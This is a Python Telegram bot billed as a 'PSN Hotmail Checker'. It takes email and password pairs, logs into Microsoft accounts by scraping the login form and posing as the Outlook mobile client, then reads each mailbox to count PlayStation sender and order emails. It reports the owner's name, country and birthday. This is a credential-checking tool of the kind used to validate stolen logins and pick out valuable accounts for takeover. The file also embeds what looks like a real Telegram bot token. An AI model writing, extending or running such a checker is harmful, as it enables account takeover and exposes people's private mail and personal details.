import re
import json
import logging
from urllib.parse import urlparse, parse_qs, quote

import requests
from bs4 import BeautifulSoup
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

# ---------- Configuration ----------
TELEGRAM_TOKEN = "7987320817:AAFo4lhgMfmgZTojAnsXRJJFMhva1CPR4hE"  # Replace with your bot token

# Microsoft OAuth endpoints
AUTHORIZE_URL = "https://login.live.com/oauth20_authorize.srf"
LOGIN_URL = "https://login.live.com/ppsecure/post.srf"
TOKEN_URL = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
GRAPH_API_BASE = "https://graph.microsoft.com/v1.0"

CLIENT_ID = "0000000048170EF2"  # Outlook mobile client ID
REDIRECT_URI = "https://login.live.com/oauth20_desktop.srf"
SCOPE = "openid profile email Mail.Read User.Read"

# PSN related senders (exact or partial)
PSN_SENDERS = [
    "sony@txn-email.playstation.com",
    "sony@email.sonyentertainmentnetwork.com",
    "sony@txn-email01.playstation.com",
    "sony@txn-email02.playstation.com",
    "sony@txn-email03.playstation.com"
]

logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)


# ---------- Microsoft Login Helpers ----------
def extract_ppft_and_context(html: str):
    """Extract PPFT and contextId from the login page."""
    soup = BeautifulSoup(html, "html.parser")
    ppft = None
    context = None
    for inp in soup.find_all("input"):
        if inp.get("name") == "PPFT":
            ppft = inp.get("value")
        elif inp.get("name") == "ctx":
            context = inp.get("value")
    return ppft, context


def perform_login(email: str, password: str):
    """
    Perform Microsoft login and return access_token, refresh_token, id_token, and user CID.
    Returns None if login fails or 2FA is required.
    """
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-G988N Build/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/95.0.4638.74 Mobile Safari/537.36"
    })

    # Step 1: GET authorize page to obtain initial cookies and PPFT/ctx
    params = {
        "client_id": CLIENT_ID,
        "scope": SCOPE,
        "redirect_uri": REDIRECT_URI,
        "response_type": "code",
        "display": "touch",
        "locale": "en",
    }
    resp = session.get(AUTHORIZE_URL, params=params, allow_redirects=False)
    if resp.status_code == 302:
        # Sometimes redirects directly to login page
        login_url = resp.headers["Location"]
        resp = session.get(login_url)

    ppft, ctx = extract_ppft_and_context(resp.text)
    if not ppft or not ctx:
        logger.error("Could not extract PPFT or ctx from login page")
        return None

    # Step 2: POST credentials
    login_data = {
        "login": email,
        "loginfmt": email,
        "passwd": password,
        "PPFT": ppft,
        "ctx": ctx,
        "type": "11",
        "LoginOptions": "1",
        "NewUser": "1",
        "i13": "1",
        "ps": "2",
        "psRNGCDefaultType": "1",
        "PPSX": "Pas",
        "canary": "",
        "hpgrequestid": "",
    }
    resp = session.post(LOGIN_URL, data=login_data, allow_redirects=False)

    # Follow redirects manually to detect 2FA / success
    while resp.status_code in (301, 302, 303, 307, 308):
        location = resp.headers["Location"]
        if "oauth20_desktop.srf" in location and "code=" in location:
            # Success – extract code
            parsed = urlparse(location)
            code = parse_qs(parsed.query).get("code", [None])[0]
            if code:
                return exchange_code_for_tokens(code)
        elif "recover?" in location or "identity/confirm" in location or "Abuse?" in location:
            logger.info("2FA or recovery required")
            return {"error": "2FA_REQUIRED"}
        elif "login.live.com" in location:
            # Another redirect – follow
            resp = session.get(location, allow_redirects=False)
        else:
            break
    logger.warning("Login did not produce a code. Final URL: %s", resp.url if resp else "None")
    return None


def exchange_code_for_tokens(code: str):
    """Exchange authorization code for tokens."""
    data = {
        "client_id": CLIENT_ID,
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": REDIRECT_URI,
        "scope": SCOPE,
    }
    resp = requests.post(TOKEN_URL, data=data)
    if resp.status_code != 200:
        logger.error("Token exchange failed: %s", resp.text)
        return None
    tokens = resp.json()
    # Extract CID from id_token (optional, not strictly needed for Graph)
    id_token = tokens.get("id_token")
    cid = None
    if id_token:
        # id_token is JWT; parse payload (base64)
        parts = id_token.split(".")
        if len(parts) > 1:
            import base64
            payload = base64.urlsafe_b64decode(parts[1] + "==").decode()
            data = json.loads(payload)
            cid = data.get("cid")
    return {
        "access_token": tokens["access_token"],
        "refresh_token": tokens.get("refresh_token"),
        "id_token": id_token,
        "cid": cid
    }


# ---------- Graph API Helpers ----------
def get_user_info(access_token: str):
    """Fetch user profile (display name, country, birth date)."""
    headers = {"Authorization": f"Bearer {access_token}"}
    resp = requests.get(f"{GRAPH_API_BASE}/me", headers=headers)
    if resp.status_code != 200:
        return {}
    data = resp.json()
    return {
        "displayName": data.get("displayName"),
        "country": data.get("country"),
        "birthday": data.get("birthday")  # may be null
    }


def search_messages(access_token: str, query: str):
    """Search messages using Graph API $search parameter."""
    headers = {"Authorization": f"Bearer {access_token}"}
    params = {"$search": f'"{query}"', "$top": 100}
    resp = requests.get(f"{GRAPH_API_BASE}/me/messages", headers=headers, params=params)
    if resp.status_code != 200:
        logger.error("Search failed: %s", resp.text)
        return []
    return resp.json().get("value", [])


def count_psn_emails(access_token: str):
    """Count emails from known PSN senders."""
    total = 0
    for sender in PSN_SENDERS:
        # Use $filter on sender email address
        headers = {"Authorization": f"Bearer {access_token}"}
        params = {"$filter": f"from/emailAddress/address eq '{sender}'", "$top": 1, "$count": "true"}
        resp = requests.get(f"{GRAPH_API_BASE}/me/messages", headers=headers, params=params)
        if resp.status_code == 200:
            count = resp.json().get("@odata.count", 0)
            total += count
        else:
            logger.warning("Failed to count sender %s: %s", sender, resp.text)
    return total


def count_order_emails(access_token: str):
    """Count emails containing 'PlayStation Order Number' or similar."""
    # Search for common order phrases
    queries = ["PlayStation Order Number", "PlayStation Numéro de commande", "PlayStation Bestellnummer"]
    total_orders = 0
    for q in queries:
        messages = search_messages(access_token, q)
        # Count only unique conversations? Simple approach: count all matching messages
        total_orders += len(messages)
    return total_orders


# ---------- Main Check Function ----------
async def check_account(email: str, password: str):
    """Perform full check and return a formatted string with results."""
    # 1. Login
    result = perform_login(email, password)
    if result is None:
        return "❌ Login failed. Invalid credentials or network error."
    if isinstance(result, dict) and result.get("error") == "2FA_REQUIRED":
        return "🔐 Two-factor authentication is enabled on this account. Cannot proceed."

    access_token = result.get("access_token")
    if not access_token:
        return "❌ Failed to obtain access token."

    # 2. User info
    user_info = get_user_info(access_token)
    display = user_info.get("displayName", "N/A")
    country = user_info.get("country", "N/A")
    birthday = user_info.get("birthday", "N/A")

    # 3. Count PSN emails
    psn_count = count_psn_emails(access_token)
    # 4. Count order emails
    orders = count_order_emails(access_token)

    # Build report
    report = f"✅ *Account valid*\n"
    report += f"📧 *Email*: `{email}`\n"
    report += f"👤 *Name*: {display}\n"
    report += f"🌍 *Country*: {country}\n"
    report += f"🎂 *Birthday*: {birthday}\n"
    report += f"📬 *PSN emails*: {psn_count}\n"
    report += f"🛒 *Order emails*: {orders}\n"
    if psn_count > 0:
        report += "🎮 *This Hotmail is linked to a PlayStation Network account!*"
    else:
        report += "❌ *No PSN activity found.*"
    return report


# ---------- Telegram Bot Handlers ----------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🎮 *PSN Hotmail Checker Bot*\n\n"
        "Send /check `email password` to verify if a Hotmail account is linked to PlayStation Network.\n\n"
        "Example:\n`/check john.doe@hotmail.com MySecretPass123`\n\n"
        "⚠️ Passwords are *not* stored. Use at your own risk.",
        parse_mode="Markdown"
    )


async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args or len(context.args) < 2:
        await update.message.reply_text("Usage: `/check email password`", parse_mode="Markdown")
        return

    email = context.args[0]
    password = " ".join(context.args[1:])  # in case password contains spaces
    await update.message.reply_text(f"🔍 Checking `{email}`... This may take up to 30 seconds.", parse_mode="Markdown")

    try:
        report = await check_account(email, password)
        await update.message.reply_text(report, parse_mode="Markdown")
    except Exception as e:
        logger.exception("Error during check")
        await update.message.reply_text(f"⚠️ An error occurred: {str(e)}")


def main():
    app = Application.builder().token(TELEGRAM_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", start))
    app.add_handler(CommandHandler("check", check_command))
    logger.info("Bot started. Press Ctrl+C to stop.")
    app.run_polling()


if __name__ == "__main__":
    main()